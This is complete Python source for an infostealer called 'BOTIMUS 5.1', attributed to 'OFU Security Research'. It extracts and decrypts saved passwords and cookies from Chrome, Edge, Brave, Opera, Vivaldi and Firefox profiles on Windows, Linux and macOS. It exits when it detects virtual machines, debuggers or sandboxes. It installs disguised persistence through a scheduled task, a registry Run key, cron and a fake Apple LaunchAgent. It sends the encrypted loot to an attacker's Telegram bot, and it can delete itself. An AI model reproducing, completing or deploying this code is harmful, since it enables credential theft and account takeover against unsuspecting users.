#!/usr/bin/env python3
"""
BOTIMUS 5.1 – Telegram-First Credential Extractor
Author: OFU Security Research
"""
import os, sys, json, base64, sqlite3, shutil, tempfile, platform, logging, hashlib, gzip
import subprocess, time, random, threading, ctypes, struct
from datetime import datetime
from typing import Dict, List, Optional, Tuple, Any

# Cryptography
try:
    from cryptography.hazmat.primitives.ciphers.aead import AESGCM
    from cryptography.hazmat.backends import default_backend
    from cryptography.hazmat.primitives import hashes
    from cryptography.hazmat.primitives.kdf.pbkdf2 import PBKDF2HMAC
    from cryptography.fernet import Fernet
except ImportError:
    pass

# Windows specific
if platform.system() == "Windows":
    try:
        import win32crypt, winreg
    except:
        win32crypt = winreg = None
    try:
        import wmi
    except:
        wmi = None

try:
    import requests
except:
    requests = None

try:
    from Crypto.Cipher import AES
    from Crypto.Util.Padding import unpad
except:
    AES = None

# ------------------------------------------------------------------
# ENVIRONMENT LOADER
# ------------------------------------------------------------------
class EnvLoader:
    def __init__(self):
        self.env = {}
        self._load_os()
        self._load_dotenv()
    def _load_os(self):
        for k, v in os.environ.items():
            self.env[k] = v
    def _load_dotenv(self):
        for path in ['.env', '.env.local']:
            if os.path.exists(path):
                try:
                    with open(path, 'r') as f:
                        for line in f:
                            line = line.strip()
                            if line and not line.startswith('#') and '=' in line:
                                k, v = line.split('=', 1)
                                self.env[k.strip()] = v.strip().strip('"\'')
                    break
                except:
                    pass
    def get(self, k, d=None):
        return self.env.get(k, d)
    def get_bool(self, k, d=False):
        return str(self.get(k, str(d).lower())).lower() in ('true', '1', 'yes', 'on')
    def get_int(self, k, d=0):
        try:
            return int(self.get(k, str(d)))
        except:
            return d

ENV = EnvLoader()

# ------------------------------------------------------------------
# CONFIGURATION
# ------------------------------------------------------------------
class Config:
    TELEGRAM_TOKEN = ENV.get('TELEGRAM_BOT_TOKEN', '')
    TELEGRAM_CHAT_ID = ENV.get('TELEGRAM_CHAT_ID', '')
    EXFIL_KEY = ENV.get('EXFIL_KEY', base64.urlsafe_b64encode(os.urandom(32)).decode())
    ENCRYPT = ENV.get_bool('ENCRYPT_EXFIL', True)
    COMPRESS = ENV.get_bool('COMPRESS', True)
    ANTI_VM = ENV.get_bool('ANTI_VM', True)
    KILL_ON_DEBUG = ENV.get_bool('KILL_ON_DEBUG', True)
    EXIT_ON_SANDBOX = ENV.get_bool('EXIT_ON_SANDBOX', True)
    PERSISTENCE = ENV.get_bool('PERSISTENCE', True)
    MAX_RETRIES = ENV.get_int('MAX_RETRIES', 3)
    RETRY_DELAY = ENV.get_int('RETRY_DELAY', 5)
    TIMEOUT = ENV.get_int('TIMEOUT', 30)
    EXTRACT_PASSWORDS = ENV.get_bool('EXTRACT_PASSWORDS', True)
    EXTRACT_COOKIES = ENV.get_bool('EXTRACT_COOKIES', True)
    SELF_DESTRUCT = ENV.get_bool('SELF_DESTRUCT', False)
    DEBUG = ENV.get_bool('DEBUG', False)
    BROWSERS = {
        'chrome': ENV.get_bool('BROWSER_CHROME', True),
        'edge': ENV.get_bool('BROWSER_EDGE', True),
        'brave': ENV.get_bool('BROWSER_BRAVE', True),
        'opera': ENV.get_bool('BROWSER_OPERA', True),
        'vivaldi': ENV.get_bool('BROWSER_VIVALDI', True),
        'chromium': ENV.get_bool('BROWSER_CHROMIUM', True),
        'firefox': ENV.get_bool('BROWSER_FIREFOX', True),
    }

CONFIG = Config()

# ------------------------------------------------------------------
# LOGGING
# ------------------------------------------------------------------
LOG_LEVEL = logging.DEBUG if CONFIG.DEBUG else logging.INFO
logging.basicConfig(level=LOG_LEVEL, format='%(asctime)s - %(levelname)s - %(message)s')
logger = logging.getLogger('Botimus')

# ------------------------------------------------------------------
# ANTI-ANALYSIS
# ------------------------------------------------------------------
def anti_analysis_check() -> bool:
    if not CONFIG.ANTI_VM:
        return False
    try:
        vm_indicators = ['vbox', 'vmware', 'virtualbox', 'qemu', 'hyper-v', 'kvm']
        if platform.system() == "Windows" and wmi:
            try:
                c = wmi.WMI()
                for proc in c.Win32_ComputerSystem():
                    if any(ind in str(proc.Model).lower() for ind in vm_indicators):
                        return True
            except:
                pass
        else:
            try:
                with open("/proc/cpuinfo", "r") as f:
                    if any(ind in f.read().lower() for ind in vm_indicators):
                        return True
            except:
                pass
        if platform.system() == "Windows" and CONFIG.KILL_ON_DEBUG:
            try:
                if ctypes.windll.kernel32.IsDebuggerPresent():
                    return True
            except:
                pass
        if CONFIG.EXIT_ON_SANDBOX:
            user = (os.getenv("USERNAME") or os.getenv("USER") or "").lower()
            if any(x in user for x in ['sandbox', 'virus', 'malware', 'test', 'sample', 'analysis']):
                return True
            start = time.time()
            time.sleep(0.05)
            if time.time() - start < 0.02:
                return True
    except:
        pass
    return False

# ------------------------------------------------------------------
# CHROME CRYPTO
# ------------------------------------------------------------------
class ChromeCrypto:
    @staticmethod
    def get_master_key(path):
        try:
            with open(path, 'r') as f:
                data = json.load(f)
            ek = base64.b64decode(data['os_crypt']['encrypted_key'])
            if ek.startswith(b'DPAPI'):
                ek = ek[5:]
                if platform.system() == "Windows" and win32crypt:
                    return win32crypt.CryptUnprotectData(ek, None, None, None, 0)[1]
                return None
            elif ek.startswith(b'APPB'):
                ek = ek[4:]
                if platform.system() == "Darwin":
                    try:
                        r = subprocess.run(["security", "find-generic-password", "-wa", "Chrome"],
                                         capture_output=True, text=True, timeout=5)
                        if r.returncode == 0 and r.stdout.strip():
                            return r.stdout.strip().encode()
                    except:
                        pass
                try:
                    salt = b'saltysalt'
                    return PBKDF2HMAC(algorithm=hashes.SHA256(), length=16, salt=salt,
                                     iterations=1003, backend=default_backend()).derive(ek)
                except:
                    return None
            else:
                if platform.system() == "Windows" and win32crypt:
                    try:
                        return win32crypt.CryptUnprotectData(ek, None, None, None, 0)[1]
                    except:
                        pass
                try:
                    salt = b'saltysalt'
                    return PBKDF2HMAC(algorithm=hashes.SHA256(), length=16, salt=salt,
                                     iterations=1003, backend=default_backend()).derive(ek[:16])
                except:
                    return None
        except:
            return None

    @staticmethod
    def decrypt_v10(ev, mk):
        try:
            if ev.startswith(b'v10') or ev.startswith(b'v11'):
                ev = ev[3:]
            for n in [12, 16]:
                try:
                    nonce = ev[:n]
                    tag_start = len(ev) - 16
                    cipher = AESGCM(mk)
                    d = cipher.decrypt(nonce, ev[n:tag_start] + ev[tag_start:], None)
                    return d.decode('utf-8', errors='ignore')
                except:
                    pass
            return None
        except:
            return None

    @staticmethod
    def decrypt_value(ev, mk):
        if not ev or not mk:
            return None
        if ev.startswith(b'v10') or ev.startswith(b'v11'):
            return ChromeCrypto.decrypt_v10(ev, mk)
        if platform.system() == "Windows" and win32crypt:
            try:
                return win32crypt.CryptUnprotectData(ev, None, None, None, 0)[1].decode('utf-8')
            except:
                pass
        return None

# ------------------------------------------------------------------
# FIREFOX CRYPTO
# ------------------------------------------------------------------
class FirefoxCrypto:
    @staticmethod
    def get_keys(path):
        try:
            db = os.path.join(path, "key4.db")
            if not os.path.exists(db):
                db = os.path.join(path, "key3.db")
                if not os.path.exists(db):
                    return None
            conn = sqlite3.connect(db)
            c = conn.cursor()
            r = {}
            try:
                c.execute("SELECT item1 FROM metadata WHERE id='password'")
                row = c.fetchone()
                if row:
                    r['global_salt'] = row[0]
            except:
                pass
            try:
                c.execute("SELECT a11 FROM nssPrivate")
                row = c.fetchone()
                if row:
                    r['a11'] = row[0]
            except:
                pass
            conn.close()
            return r if r else None
        except:
            return None

    @staticmethod
    def decrypt_entry(ed, keys):
        try:
            if not keys or len(ed) < 20 or not AES:
                return None
            salt = ed[:16]
            ct = ed[16:]
            if 'global_salt' in keys and 'a11' in keys:
                k = PBKDF2HMAC(algorithm=hashes.SHA256(), length=16,
                              salt=keys['global_salt'] + salt, iterations=1003,
                              backend=default_backend()).derive(b'')
                d = AES.new(k, AES.MODE_CBC, iv=b'\x00'*16).decrypt(ct)
                try:
                    d = unpad(d, AES.block_size)
                except:
                    pass
                return d.decode('utf-8', errors='ignore')
            return None
        except:
            return None

    @staticmethod
    def extract_logins(path, keys=None):
        lp = os.path.join(path, "logins.json")
        if not os.path.exists(lp):
            return []
        try:
            with open(lp, 'r') as f:
                data = json.load(f)
            out = []
            for e in data.get("logins", []):
                try:
                    u = p = ""
                    if keys and e.get("encryptedUsername"):
                        try:
                            u = FirefoxCrypto.decrypt_entry(base64.b64decode(e['encryptedUsername']), keys) or u
                        except:
                            pass
                    if keys and e.get("encryptedPassword"):
                        try:
                            p = FirefoxCrypto.decrypt_entry(base64.b64decode(e['encryptedPassword']), keys) or p
                        except:
                            pass
                    if not u and e.get("username"):
                        u = e.get("username", "")
                    if not p and e.get("password"):
                        p = e.get("password", "")
                    if e.get("hostname") and (u or p):
                        out.append({'url': e['hostname'], 'user': u or "", 'pass': p or ""})
                except:
                    continue
            return out
        except:
            return []

# ------------------------------------------------------------------
# BROWSER EXTRACTOR
# ------------------------------------------------------------------
class BrowserExtractor:
    def __init__(self, name, path):
        self.name = name
        self.path = path
        self.is_chromium = any(x in name.lower() for x in ['chrome','edge','brave','opera','vivaldi','chromium'])
        self.is_firefox = 'firefox' in name.lower()
        self.mk = None
        self.fk = None
        if self.is_chromium:
            ls = os.path.join(path, "Local State")
            if os.path.exists(ls):
                self.mk = ChromeCrypto.get_master_key(ls)
        elif self.is_firefox:
            self.fk = FirefoxCrypto.get_keys(path)

    def extract_passwords(self):
        if not CONFIG.EXTRACT_PASSWORDS:
            return []
        if self.is_chromium:
            return self._chromium_passwords()
        elif self.is_firefox:
            return FirefoxCrypto.extract_logins(self.path, self.fk)
        return []

    def extract_cookies(self):
        if not CONFIG.EXTRACT_COOKIES:
            return []
        if self.is_chromium:
            return self._chromium_cookies()
        elif self.is_firefox:
            return self._firefox_cookies()
        return []

    def _chromium_passwords(self):
        db = os.path.join(self.path, "Login Data")
        if not os.path.exists(db):
            return []
        td = tempfile.NamedTemporaryFile(delete=False, suffix='.db').name
        try:
            shutil.copy2(db, td)
            out = []
            conn = sqlite3.connect(td)
            conn.text_factory = bytes
            c = conn.cursor()
            c.execute("SELECT origin_url, username_value, password_value FROM logins")
            for url, user, ep in c.fetchall():
                if not url or not ep:
                    continue
                dp = None
                if self.mk:
                    dp = ChromeCrypto.decrypt_value(ep, self.mk)
                if dp is None and not ep.startswith(b'v10') and not ep.startswith(b'v11'):
                    try:
                        dp = ep.decode('utf-8', errors='ignore')
                    except:
                        pass
                if dp:
                    out.append({
                        'url': url.decode('utf-8', errors='ignore') if isinstance(url, bytes) else url,
                        'user': user.decode('utf-8', errors='ignore') if isinstance(user, bytes) and user else "",
                        'pass': dp
                    })
            conn.close()
            return out
        except Exception as e:
            logger.error(f"Password error ({self.name}): {e}")
            return []
        finally:
            if os.path.exists(td):
                try:
                    os.unlink(td)
                except:
                    pass

    def _chromium_cookies(self):
        paths = [os.path.join(self.path, "Network", "Cookies"), os.path.join(self.path, "Cookies")]
        db = None
        for p in paths:
            if os.path.exists(p):
                db = p
                break
        if not db:
            return []
        td = tempfile.NamedTemporaryFile(delete=False, suffix='.db').name
        try:
            shutil.copy2(db, td)
            out = []
            conn = sqlite3.connect(td)
            conn.text_factory = bytes
            c = conn.cursor()
            try:
                c.execute("SELECT host_key, name, value, encrypted_value FROM cookies")
                for host, name, val, ev in c.fetchall():
                    dv = val
                    if ev and self.mk:
                        dv = ChromeCrypto.decrypt_value(ev, self.mk)
                    elif val and isinstance(val, bytes):
                        try:
                            dv = val.decode('utf-8', errors='ignore')
                        except:
                            dv = str(val)
                    if dv and dv != "" and dv != " ":
                        out.append({
                            'host': host.decode('utf-8', errors='ignore') if isinstance(host, bytes) else str(host),
                            'name': name.decode('utf-8', errors='ignore') if isinstance(name, bytes) else str(name),
                            'value': dv
                        })
            except:
                c.execute("SELECT host_key, name, value FROM cookies")
                for host, name, val in c.fetchall():
                    if val and isinstance(val, bytes):
                        try:
                            dv = val.decode('utf-8', errors='ignore')
                            if dv:
                                out.append({
                                    'host': host.decode('utf-8', errors='ignore') if isinstance(host, bytes) else str(host),
                                    'name': name.decode('utf-8', errors='ignore') if isinstance(name, bytes) else str(name),
                                    'value': dv
                                })
                        except:
                            pass
            conn.close()
            return out
        except Exception as e:
            logger.error(f"Cookie error ({self.name}): {e}")
            return []
        finally:
            if os.path.exists(td):
                try:
                    os.unlink(td)
                except:
                    pass

    def _firefox_cookies(self):
        db = os.path.join(self.path, "cookies.sqlite")
        if not os.path.exists(db):
            return []
        td = tempfile.NamedTemporaryFile(delete=False, suffix='.db').name
        try:
            shutil.copy2(db, td)
            out = []
            conn = sqlite3.connect(td)
            c = conn.cursor()
            c.execute("SELECT host, name, value FROM moz_cookies")
            for host, name, val in c.fetchall():
                if val and isinstance(val, bytes):
                    try:
                        dv = val.decode('utf-8', errors='ignore')
                        if dv:
                            out.append({
                                'host': str(host) if host else "",
                                'name': str(name) if name else "",
                                'value': dv
                            })
                    except:
                        pass
            conn.close()
            return out
        except:
            return []
        finally:
            if os.path.exists(td):
                try:
                    os.unlink(td)
                except:
                    pass

# ------------------------------------------------------------------
# BROWSER DISCOVERY
# ------------------------------------------------------------------
def discover_browsers():
    browsers = []
    system = platform.system()
    home = os.path.expanduser("~")
    if system == "Windows":
        appdata = os.getenv('LOCALAPPDATA')
        roaming = os.getenv('APPDATA')
        paths = {
            "Chrome": os.path.join(appdata, "Google", "Chrome", "User Data"),
            "Edge": os.path.join(appdata, "Microsoft", "Edge", "User Data"),
            "Brave": os.path.join(appdata, "BraveSoftware", "Brave-Browser", "User Data"),
            "Opera": os.path.join(roaming, "Opera Software", "Opera Stable"),
            "Vivaldi": os.path.join(appdata, "Vivaldi", "User Data"),
            "Chromium": os.path.join(appdata, "Chromium", "User Data"),
        }
        ff_base = os.path.join(roaming, "Mozilla", "Firefox", "Profiles")
    elif system == "Linux":
        paths = {
            "Chrome": os.path.join(home, ".config", "google-chrome"),
            "Edge": os.path.join(home, ".config", "microsoft-edge"),
            "Brave": os.path.join(home, ".config", "BraveSoftware", "Brave-Browser"),
            "Opera": os.path.join(home, ".config", "opera"),
            "Vivaldi": os.path.join(home, ".config", "vivaldi"),
            "Chromium": os.path.join(home, ".config", "chromium"),
        }
        ff_base = os.path.join(home, ".mozilla", "firefox")
    elif system == "Darwin":
        app_support = os.path.join(home, "Library", "Application Support")
        paths = {
            "Chrome": os.path.join(app_support, "Google", "Chrome"),
            "Edge": os.path.join(app_support, "Microsoft Edge"),
            "Brave": os.path.join(app_support, "BraveSoftware", "Brave-Browser"),
            "Opera": os.path.join(app_support, "com.operasoftware.Opera"),
            "Vivaldi": os.path.join(app_support, "Vivaldi"),
            "Chromium": os.path.join(app_support, "Chromium"),
        }
        ff_base = os.path.join(home, "Library", "Application Support", "Firefox", "Profiles")
    else:
        return browsers

    for name, base in paths.items():
        if not CONFIG.BROWSERS.get(name.lower(), True):
            continue
        if not os.path.exists(base):
            continue
        profiles = []
        for item in os.listdir(base):
            full = os.path.join(base, item)
            if os.path.isdir(full) and (item == "Default" or item.startswith("Profile ")):
                profiles.append(item)
        if not profiles:
            if (os.path.exists(os.path.join(base, "Login Data")) or 
                os.path.exists(os.path.join(base, "Cookies")) or
                os.path.exists(os.path.join(base, "Network", "Cookies"))):
                browsers.append((name, base))
        else:
            for p in profiles:
                browsers.append((f"{name}_{p}", os.path.join(base, p)))

    if CONFIG.BROWSERS.get('firefox', True) and os.path.exists(ff_base):
        for profile in os.listdir(ff_base):
            full = os.path.join(ff_base, profile)
            if os.path.isdir(full) and (profile.endswith(".default") or 
               profile.endswith(".default-release") or
               os.path.exists(os.path.join(full, "logins.json"))):
                browsers.append((f"Firefox_{profile}", full))
    return browsers

# ------------------------------------------------------------------
# DATA PACKAGING
# ------------------------------------------------------------------
def prepare_payload(data):
    j = json.dumps(data, indent=2, default=str).encode('utf-8')
    if CONFIG.COMPRESS:
        j = gzip.compress(j)
    if CONFIG.ENCRYPT:
        k = CONFIG.EXFIL_KEY.encode()
        if len(k) not in (16, 24, 32):
            k = hashlib.sha256(k).digest()
        f = Fernet(base64.urlsafe_b64encode(k))
        j = f.encrypt(j)
    return base64.b64encode(j).decode('ascii')

# ------------------------------------------------------------------
# TELEGRAM EXFILTRATION
# ------------------------------------------------------------------
def exfiltrate_to_telegram(payload):
    token = CONFIG.TELEGRAM_TOKEN
    chat_id = CONFIG.TELEGRAM_CHAT_ID
    if not token or not chat_id:
        logger.error("Telegram credentials missing")
        return False
    if not requests:
        logger.error("Requests library missing")
        return False
    for attempt in range(CONFIG.MAX_RETRIES):
        try:
            url = f"https://api.telegram.org/bot{token}/sendDocument"
            files = {'document': (f'data_{int(time.time())}.bin', base64.b64decode(payload))}
            data = {'chat_id': chat_id, 'caption': f'🔐 {platform.node()} - {datetime.now().strftime("%Y-%m-%d %H:%M")}'}
            r = requests.post(url, files=files, data=data, timeout=CONFIG.TIMEOUT)
            if r.status_code == 200:
                logger.info("✅ Telegram exfil successful")
                return True
            logger.warning(f"Telegram attempt {attempt+1} failed: {r.status_code}")
        except Exception as e:
            logger.error(f"Telegram error: {e}")
        time.sleep(CONFIG.RETRY_DELAY * (attempt + 1))
    return False

# ------------------------------------------------------------------
# PERSISTENCE
# ------------------------------------------------------------------
def install_persistence():
    if not CONFIG.PERSISTENCE:
        return
    try:
        sp = os.path.abspath(sys.argv[0])
        system = platform.system()
        if system == "Windows":
            tn = f"SystemUpdate_{random.randint(1000,9999)}"
            subprocess.run(f'schtasks /create /tn "{tn}" /tr "{sys.executable} {sp}" /sc onlogon /rl highest /f',
                          shell=True, capture_output=True)
            try:
                k = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Run",
                                  0, winreg.KEY_SET_VALUE)
                winreg.SetValueEx(k, "SystemUpdate", 0, winreg.REG_SZ, f'"{sys.executable}" "{sp}"')
                winreg.CloseKey(k)
            except:
                pass
        elif system in ("Linux", "Darwin"):
            cron = f"@reboot {sys.executable} {sp} > /dev/null 2>&1\n"
            try:
                existing = subprocess.check_output(["crontab", "-l"], stderr=subprocess.DEVNULL).decode()
            except:
                existing = ""
            if sp not in existing:
                with tempfile.NamedTemporaryFile(mode='w', delete=False) as tmp:
                    tmp.write(existing + cron)
                subprocess.run(["crontab", tmp.name], capture_output=True)
                os.unlink(tmp.name)
            if system == "Darwin":
                try:
                    plist = f'''<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0"><dict>
<key>Label</key><string>com.apple.systemupdate</string>
<key>ProgramArguments</key><array><string>{sys.executable}</string><string>{sp}</string></array>
<key>RunAtLoad</key><true/>
</dict></plist>'''
                    pp = os.path.expanduser("~/Library/LaunchAgents/com.apple.systemupdate.plist")
                    with open(pp, 'w') as f:
                        f.write(plist)
                    subprocess.run(["launchctl", "load", pp], capture_output=True)
                except:
                    pass
        logger.info("Persistence installed")
    except Exception as e:
        logger.error(f"Persistence error: {e}")

# ------------------------------------------------------------------
# SELF-DESTRUCT
# ------------------------------------------------------------------
def self_destruct():
    if not CONFIG.SELF_DESTRUCT:
        return
    try:
        if platform.system() == "Windows":
            script = f"Start-Sleep -Seconds 2; Remove-Item -Path '{sys.argv[0]}' -Force"
            with tempfile.NamedTemporaryFile(mode='w', suffix='.ps1', delete=False) as f:
                f.write(script)
            subprocess.Popen(["powershell", "-ExecutionPolicy", "Bypass", "-File", f.name],
                           shell=True, creationflags=0x08000000)
        else:
            script = f"#!/bin/bash\nsleep 2\nrm -f {sys.argv[0]}"
            with tempfile.NamedTemporaryFile(mode='w', suffix='.sh', delete=False) as f:
                f.write(script)
            os.chmod(f.name, 0o755)
            subprocess.Popen([f.name], shell=True)
        logger.info("Self-destruct scheduled")
    except Exception as e:
        logger.error(f"Self-destruct error: {e}")

# ------------------------------------------------------------------
# MAIN
# ------------------------------------------------------------------
def main():
    try:
        logger.info("=" * 50)
        logger.info("BOTIMUS 5.1 - Telegram-First Edition")
        logger.info(f"Platform: {platform.system()} {platform.version()}")
        logger.info(f"Time: {datetime.now().isoformat()}")
        logger.info("=" * 50)

        if anti_analysis_check():
            logger.info("Anti-analysis triggered, exiting")
            sys.exit(0)

        if len(sys.argv) == 1:
            threading.Thread(target=install_persistence, daemon=True).start()

        browsers = discover_browsers()
        logger.info(f"Found {len(browsers)} browser profiles")

        data = {
            'timestamp': datetime.now().isoformat(),
            'hostname': platform.node(),
            'username': os.getenv('USERNAME') or os.getenv('USER') or '',
            'os': platform.system(),
            'extracted': {}
        }

        total_pw = total_cookies = 0
        for name, path in browsers:
            logger.debug(f"Processing: {name}")
            ex = BrowserExtractor(name, path)
            pw = ex.extract_passwords()
            ck = ex.extract_cookies()
            if pw or ck:
                data['extracted'][name] = {'passwords': pw, 'cookies': ck}
                total_pw += len(pw)
                total_cookies += len(ck)

        if not data['extracted']:
            data['extracted']['note'] = 'No data found'

        logger.info(f"Extracted {total_pw} passwords, {total_cookies} cookies")

        payload = prepare_payload(data)

        if exfiltrate_to_telegram(payload):
            logger.info("✅ Data sent to Telegram")
        else:
            logger.warning("⚠️ Telegram failed - saving locally")
            with open('botimus_fallback.bin', 'wb') as f:
                f.write(base64.b64decode(payload))

        self_destruct()

        for f in os.listdir(tempfile.gettempdir()):
            if f.startswith('tmp') and f.endswith('.db'):
                try:
                    os.unlink(os.path.join(tempfile.gettempdir(), f))
                except:
                    pass

        logger.info("Botimus complete")
        sys.exit(0)
    except Exception as e:
        logger.critical(f"Fatal: {e}")
        import traceback
        logger.critical(traceback.format_exc())
        sys.exit(1)

if __name__ == "__main__":
    main()
